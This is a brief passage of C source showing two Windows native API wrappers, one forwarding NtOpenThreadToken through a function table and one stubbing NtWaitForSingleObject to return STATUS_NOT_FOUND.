{ return ApiNt->NtOpenThreadToken(ThreadHandle, DesiredAccess, OpenAsSelf, TokenHandle); }

NTSTATUS Sys_NtWaitForSingleObject(HANDLE Handle, BOOLEAN Alertable, PLARGE_INTEGER Timeout)
{ (void)Handle; (void)Alertable; (void)Timeout; return STATUS_NOT_FOUND; }

#endif
